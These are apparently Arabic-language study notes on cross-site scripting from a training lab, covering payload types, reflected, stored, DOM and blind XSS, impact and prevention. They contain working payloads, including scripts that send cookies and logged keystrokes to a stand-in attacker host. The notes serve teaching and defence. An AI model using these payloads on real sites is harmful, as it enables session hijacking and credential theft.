## 1. XSS Payloads 🚀

**Payload يعني إيه؟**

- في XSS الـ Payload هو الكود (غالبًا JavaScript) اللي المهاجم عايز يشغّله على جهاز الضحية.
    
- بيتكوّن من جزئين:
    
    1. **Intention (الهدف)** → المهاجم عايز يعمل إيه بالظبط؟ (Alert؟ سرقة Cookie؟ Keylogger؟)
        
    2. **Modification (التعديل)** → إزاي نغير الكود عشان يشتغل في المكان اللي لقيناه.
        

---

## 2. Types of Payloads 🎯

### 2.1 Proof of Concept (PoC)

- الهدف: إثبات إن الثغرة موجودة بس.
    
- مثال: يظهر Alert بسيط.
    

```html
<script>alert('XSS');</script>
```

---

### 2.2 Session Stealing

- الهدف: سرقة الـ **Cookies** أو الـ **Session Tokens** من الضحية.
    
- المهاجم يرسل الـ Cookie لسيرفره.
    

```html
<script>
fetch('https://hacker.thm/steal?cookie=' + btoa(document.cookie));
</script>
```

---

### 2.3 Keylogger

- الهدف: تسجيل كل ضغطة مفاتيح يكتبها الضحية.
    

```html
<script>
document.onkeypress = function(e) {
    fetch('https://hacker.thm/log?key=' + btoa(e.key));
}
</script>
```

---

### 2.4 Business Logic Attack

- الهدف: استغلال وظائف الموقع نفسها (زي تغيير الإيميل أو الباسورد).
    

```html
<script>
user.changeEmail('attacker@hacker.thm');
</script>
```

---

## 3. Types of XSS 🧩

### 3.1 Reflected XSS

- البيانات بترجع مباشرة من الطلب (HTTP Request).
    
- مثال:
    
    ```url
    https://site.com/search?q=<script>alert('XSS')</script>
    ```
    
- لازم الضحية يضغط على لينك المهاجم.
    

**Impact:**  
سرقة Cookies أو تنفيذ أوامر باسم الضحية.

**اختبارها:**

- جرب كل مكان ممكن يدخل بيانات:
    
    - Query Parameters
        
    - URL Path
        
    - HTTP Headers (نادراً)
        

---

### 3.2 Stored XSS

- الكود الضار بيتخزن (Database / Files) ويتعرض تاني لأي مستخدم.
    
- مثال: تعليق فيه JavaScript:
    
    ```html
    <p><script>alert('Hacked!')</script></p>
    ```
    
- أي حد يزور الصفحة يتأثر.
    

**Impact:**

- سرقة Sessions
    
- إعادة توجيه الضحايا
    
- تنفيذ أكواد ضارة بشكل دائم
    

**اختبارها:**

- جرب أماكن تخزن بيانات:
    
    - Comments
        
    - User Profiles
        
    - Listings
        

---

### 3.3 DOM Based XSS

- المشكلة في JavaScript اللي في المتصفح (Client-Side).
    
- مثال:
    
    ```javascript
    var input = location.hash;
    document.getElementById('result').innerHTML = input;
    ```
    
- ينفذ الكود مباشرة في الـ DOM بدون تدخل السيرفر.
    

**Impact:**

- إعادة توجيه
    
- سرقة بيانات من الصفحة
    

**اختبارها:**

- دور في الكود على:
    
    - `window.location.x`
        
    - `document.write()`
        
    - `eval()`
        

---

### 3.4 Blind XSS

- زي Stored XSS بس الضحية هو **Admin/Staff** والمهاجم مش شايف التنفيذ بنفسه.
    
- مثال: Contact Form → Ticket System داخلي.
    

**Impact:**

- سرقة Cookies أو Session لـ Staff/Admin
    
- الوصول لـ Portals داخلية
    

**اختبارها:**

- لازم الـ Payload يبعت CallBack للمهاجم.
    
- أدوات:
    
    - [XSS Hunter](https://xsshunter.com/)
        

---

## 4. Impact of XSS 💥

- سرقة Sessions → دخول بحساب الضحية.
    
- تنفيذ أفعال (تحويل أموال، تغيير بيانات).
    
- تغيير شكل الموقع (Defacement).
    
- نشر Malware (Keyloggers, Crypto-Miners).
    
- لو الضحية Admin → سيطرة كاملة.
    

---

## 5. Prevention 🔒

1. **Validate Input** (خاصة على السيرفر).
    
2. **Escape Output** (HTML, JS, CSS, URL).
    
3. **Use Security Headers**:
    
    - Content Security Policy (CSP)
        
    - HttpOnly + Secure Cookies
        
4. **Use Safe Frameworks**:
    
    - React, Angular (بيعملوا Escape تلقائي).
        
5. **Regular Testing** (Burp Suite, OWASP ZAP).
    

---

## 6. Tools 🛠️

- Burp Suite → تحليل Requests/Responses.
    
- OWASP ZAP → فحص تلقائي.
    
- Browser DevTools → فحص DOM.
    
- XSS Hunter → Blind XSS.
    

---

## 7. Summary 📌

- Payload = JavaScript ضار ينفذ في متصفح الضحية.
    
- أنواع XSS: Reflected – Stored – DOM – Blind.
    
- التأثير: من مجرد Alert لسرقة حسابات كاملة.
    
- الحماية: Validation + Escaping + Security Headers.
    

---

